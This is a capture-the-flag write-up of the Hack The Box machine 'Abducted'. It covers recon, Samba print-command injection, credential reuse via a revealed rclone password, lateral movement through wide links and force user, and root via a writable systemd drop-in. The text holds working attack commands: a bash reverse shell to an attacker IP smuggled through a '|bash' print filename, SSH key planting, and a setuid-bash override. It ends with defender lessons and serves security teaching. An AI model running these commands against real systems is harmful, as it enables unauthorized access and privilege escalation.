---
aliases: ["/writeups/htb-abducted/"]
title: "HTB — Abducted"
date: 2026-11-27
side: "red"
summary: "A Samba print-command injection (CVE-2026-4480) drops a shell as nobody, a reversible rclone password reaches a user, Samba wide links plus force user write an SSH key for lateral movement, and a writable systemd drop-in on smbd turns a group membership into root."
tags: ["htb-machine", "samba", "cve-2026-4480", "linux-privesc", "systemd", "lateral-movement"]
---
**Box:** Abducted &nbsp;·&nbsp; **OS:** Linux &nbsp;·&nbsp; **Difficulty:** Medium &nbsp;·&nbsp; **IP:** 10.129.191.240

{{< figure src="solved.png" alt="HTB solved badge for Abducted" class="solved-badge" >}}

Abducted is a chain where every link is a *configuration* decision, not a memory-corruption CVE. A print service built on an unescaped shell command, a backup password stored as reversible obfuscation, a share that forces operations to run as another user, and a systemd override directory a low-privilege group can write to. Each one is the kind of thing that ships in a real environment because it "works," and each one is a full step toward root.

## Recon

```bash
sudo nmap -sC -sV 10.129.191.240
```

```text
PORT    STATE SERVICE     VERSION
22/tcp  open  ssh         OpenSSH 9.6p1 Ubuntu 3ubuntu13.16
139/tcp open  netbios-ssn Samba smbd 4
445/tcp open  netbios-ssn Samba smbd 4

| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled but not required
```

Three services: SSH and Samba on 139/445. SMB signing is enabled but not required, and the interesting surface is clearly Samba.

### SMB enumeration

Listing shares with null authentication:

```bash
smbclient -L //10.129.191.240/ -N
```

```text
Sharename       Type      Comment
---------       ----      -------
HP-Reception    Printer   Reception printer
projects        Disk      Hartley Group Project Files
transfer        Disk      Staff file transfer
IPC$            IPC       IPC Service (Hartley Group Document Services)
```

Checking share permissions as guest:

```bash
nxc smb 10.129.191.240 -u 'guest' -p '' --shares
```

```text
Share           Permissions     Remark
-----           -----------     ------
HP-Reception    WRITE           Reception printer
projects                        Hartley Group Project Files
transfer                        Staff file transfer
```

Guest/null has **WRITE** access to the printer share. `projects` and `transfer` require authentication. Enumerating users over RPC returns a single account:

```bash
rpcclient -U '' -N 10.129.191.240 -c 'enumdomusers'
```

```text
user:[scott] rid:[0x3e8]
```

One user — **scott** (RID 1000) — and a writable printer share. That combination is the whole foothold.

## Foothold — CVE-2026-4480 (Samba print command injection)

The Samba configuration uses a custom print command:

```text
print command = /usr/local/bin/printaudit %J %s
```

CVE-2026-4480 is the case where Samba substitutes the `%J` macro (the client-supplied **job name**) into the `print command` without escaping shell metacharacters. The exploit submits a file whose *name* contains a pipe (`|bash`) and whose *content* is a shell command. When Samba builds the print command, the shell interprets the pipe and runs the spool file's contents through bash.

The filename itself is the injection vector:

```bash
echo ' bash -i >& /dev/tcp/10.10.14.25/4444 0>&1' > '|bash'
nc -lvnp 4444
smbclient //10.129.191.240/HP-Reception -N -c 'print "|bash"'
```

```text
Connection received on 10.129.191.240 51886
nobody@abducted:/var/spool/samba$
```

Shell as `nobody`.

### nobody → scott (rclone credential reuse)

Enumerating the filesystem turns up an rclone backup config:

```bash
cat /opt/offsite-backup/rclone.conf
```

```text
[offsite]
type = sftp
host = backup.hartley-group.internal
user = svc-backup
pass = HZKAxfnMj-nLm59X9gpcC2ohjQL-WqVT6yRsNw
shell_type = unix
```

The rclone `pass` is obfuscated, not encrypted — and rclone ships the tool to reverse it:

```bash
rclone reveal HZKAxfnMj-nLm59X9gpcC2ohjQL-WqVT6yRsNw
# iXzvcib3SrpZ
```

The decoded password works for scott through reuse:

```bash
su - scott
cat ~/user.txt
# ccab1***************************
```

## Lateral movement — scott → marcus (wide links + force user)

The share config (`/etc/samba/shares.conf`) for `transfer`:

```text
[transfer]
   path = /srv/transfer
   valid users = scott
   force user = marcus
   read only = no
   wide links = yes
```

Three directives line up into a write primitive:

- **`force user = marcus`** — every file operation over SMB runs as marcus.
- **`wide links = yes`** — symlinks may point outside the share directory.
- **`allow insecure wide links = yes`** (global) — permits wide links even without unix extensions.

scott owns `/srv/transfer/`, so scott can plant a symlink to marcus's home:

```bash
ln -s /home/marcus /srv/transfer/marcus-home
```

Then connect to the share as scott and drop an SSH key — because of `force user`, the write lands as marcus:

```bash
smbclient //10.129.191.240/transfer -U scott%iXzvcib3SrpZ \
  -c 'cd marcus-home; mkdir .ssh; cd .ssh; put htb_key.pub authorized_keys'
```

SSH in as marcus (the default post-quantum key exchange hung the connection; forcing `curve25519-sha256` resolved it):

```bash
ssh -i htb_key -o KexAlgorithms=curve25519-sha256 marcus@10.129.191.240
# marcus@abducted:~$
```

## Privilege escalation — systemd drop-in via operators + polkit

marcus is in the `operators` group:

```bash
id
# uid=1001(marcus) ... groups=1002(marcus),1000(operators)
```

That group has write access to the smbd service drop-in directory:

```bash
ls -ld /etc/systemd/system/smbd.service.d/
# drwxrws--- 2 root operators 4096 Jun  4 13:41 /etc/systemd/system/smbd.service.d/
```

And a custom polkit rule (`/etc/polkit-1/rules.d/49-smbd-operators.rules`) lets `operators` reload systemd and restart smbd without authentication. So marcus can write an `ExecStartPre` that runs as root when smbd starts:

```bash
echo -e '[Service]\nExecStartPre=-/bin/bash -c "cp /bin/bash /tmp/pwn; chmod 6777 /tmp/pwn"' \
  | tee /etc/systemd/system/smbd.service.d/override.conf
systemctl daemon-reload
systemctl kill --signal=SIGKILL smbd
systemctl start smbd
```

```bash
ls -la /tmp/pwn
# -rwsrwsrwx 1 root root 1446024 /tmp/pwn
/tmp/pwn -p
cat /root/root.txt
# 69a40***************************
```

## Rabbit holes

- **SPOOLSS RPC print injection** — trying CVE-2026-4480 through impacket's DCERPC SPOOLSS interface (`StartDocPrinter` with a malicious `pDocName`) created jobs but never executed. The legacy SMB print path with the `|bash` filename was the correct vector.
- **Payloads in the job name over RPC** — `$()`, backticks, semicolons and pipes with HTTP/ping callbacks all failed through the SPOOLSS path.
- **SSH post-quantum KEX hang** — SSH stalled at `expecting SSH2_MSG_KEX_ECDH_REPLY` with the default `sntrup761x25519-sha512`. Forcing `curve25519-sha256` fixed it.

## What a defender should have caught

- **An unescaped macro in a print command.** `%J` is attacker-controlled. Any `print command` that drops a client-supplied value into a shell line is a command-execution bug waiting to happen — patch Samba and strip the macro, or disable printing entirely.
- **A reversible "password" in a config file.** rclone's obfuscated passwords are trivially decoded with `rclone reveal`. Backup credentials belong in a secrets manager via `--password-command`, never in a world-readable config.
- **Password reuse between a service account and a person.** `svc-backup`'s password being scott's password turns one leak into two accounts. Unique credentials per account, enforced by a manager.
- **`wide links` plus `force user` on a writable share.** Together they let a low-privilege user write files as someone else, anywhere on disk. Disable wide links; never pair `force user` with an account that holds extra group memberships.
- **A writable systemd override directory and an over-broad polkit rule.** Write access to `*.service.d/` from a non-root group, combined with password-less `daemon-reload`/restart, is a direct root path. Restrict override directories to root and scope polkit rules as narrowly as possible — a write to a unit drop-in is a high-signal event worth alerting on.
